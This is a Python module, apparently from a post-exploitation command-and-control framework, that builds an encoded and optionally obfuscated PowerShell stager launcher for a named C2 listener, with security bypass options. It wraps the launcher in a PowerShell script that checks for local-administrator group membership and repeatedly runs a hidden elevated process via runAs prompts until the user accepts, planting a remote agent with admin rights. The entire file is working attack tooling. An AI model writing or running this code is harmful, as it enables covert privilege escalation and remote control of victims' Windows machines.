from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # staging options
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        # generate the PowerShell one-liner with all of the proper options set
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=True,
            obfuscate=launcher_obfuscate,
            obfuscation_command=launcher_obfuscate_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
            bypasses=params["Bypasses"],
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher generation.")

        enc_launcher = " ".join(launcher.split(" ")[1:])

        script = f"""
if( ($(whoami /groups) -like "*S-1-5-32-544*").length -eq 1) {{
while($True) {{
    try {{
        Start-Process "powershell" -ArgumentList "{enc_launcher}" -Verb runAs -WindowStyle hidden
        "[*] Successfully elevated!"
        break
    }}
    catch {{}}
}}
}}
else  {{
"[!] User is not a local administrator!"
}}
"""

        return context.finish_inline(script)
